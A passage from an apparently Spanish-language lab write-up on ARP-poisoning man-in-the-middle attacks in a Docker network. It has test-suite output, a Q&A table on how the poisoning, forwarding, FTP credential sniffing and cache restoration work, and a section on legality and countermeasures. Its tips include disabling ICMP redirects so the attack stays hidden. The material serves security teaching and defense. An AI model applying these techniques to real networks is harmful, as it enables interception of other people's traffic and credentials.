        10.42.0.20 dev eth0 lladdr 02:42:0a:2a:00:30 REACHABLE
  FAIL  victim -> server works after the stop
...
24 passed, 2 failed.
```

Un test que no puede fallar no demuestra nada: la versión anterior de la
suite comprobaba solo la caché de la víctima (después de un `ping` que la
arreglaba sola) y daba 22/22 con la red rota.

---

### Preguntas clave

| Pregunta | Respuesta corta |
|---|---|
| ¿Por qué el atacante no ve nada sin atacar? | El switch (aquí el bridge) entrega cada trama solo al puerto de su MAC destino. |
| ¿Por qué funciona ARP poisoning? | ARP no autentica: una respuesta no pedida actualiza la caché. |
| ¿Por qué hace falta tráfico previo? | Con `arp_accept=0`, Linux actualiza entradas existentes pero no crea nuevas por una respuesta no pedida. |
| ¿Qué es "full duplex" aquí? | Envenenar a los dos extremos para ver las dos direcciones (comandos y respuestas). |
| ¿Por qué `ip_forward`? | Para reenviar el tráfico: MITM transparente, no DoS. Se nota en el `ttl=63`. |
| ¿Y los ICMP redirects? | El atacante los manda al reenviar por la misma interfaz; delatan el ataque. Como `/proc/sys` es de solo lectura en el contenedor, se apagan desde `docker-compose.yml` (`all` y `eth0`), y el programa avisa si siguen encendidos. |
| ¿Por qué se ve el FTP en claro? | El canal de control (puerto 21) es texto plano: nombres y contraseña sin cifrar. |
| ¿Por qué salía todo duplicado? | `AF_PACKET` entrega la trama al entrar y al reenviarla; se descartan las `PACKET_OUTGOING`. |
| ¿Por qué no scapy ni libpcap? | No hace falta: con `AF_PACKET` y `struct` se construye y se lee la trama a mano. |
| ¿Restaura de verdad? | Sí, las dos cachés y la conectividad. Clave: la MAC real va dentro del mensaje ARP, no como origen Ethernet, o el switch aprende mal (sección 6). |
| ¿Cómo lo evitarías? | ARP estático, *Dynamic ARP Inspection* en el switch, y cifrado (FTPS/SFTP) para que, aun en medio, no se vea nada. |

---

### Para qué sirve en el mundo real

**Caso de uso.** Un ataque **man-in-the-middle (MITM)** en una red local: te
colocas entre dos máquinas y todo su tráfico pasa por ti. Demuestra por qué los
protocolos **sin cifrar** (FTP, HTTP, Telnet) son peligrosos en una LAN: aquí se
ven en claro los nombres de ficheros y las credenciales de FTP.

**Quién la usa.** *Pentesters* en pruebas internas y *red team*; y, en el
reverso, el *blue team* que debe detectarlo y prevenirlo. También tiene usos
legítimos: los portales cautivos de aeropuertos y cafeterías redirigen a la
página de registro con técnicas parecidas.

**Dónde SÍ y dónde NO.** Sí: en una red de laboratorio o en un *pentest* con
autorización por escrito. No: en cualquier red ajena (WiFi pública, la oficina)
— interceptar tráfico sin permiso es ilegal.

**Contramedida.** Cifrar todo (SFTP/FTPS, HTTPS, SSH), *Dynamic ARP Inspection*
en los switches, 802.1X y detección de cambios anómalos en las tablas ARP.

**Por qué importa aprenderlo.** Ves de primera mano por qué "cifra todo" no es
un eslogan, y cómo se detecta y se frena un MITM en una red real.
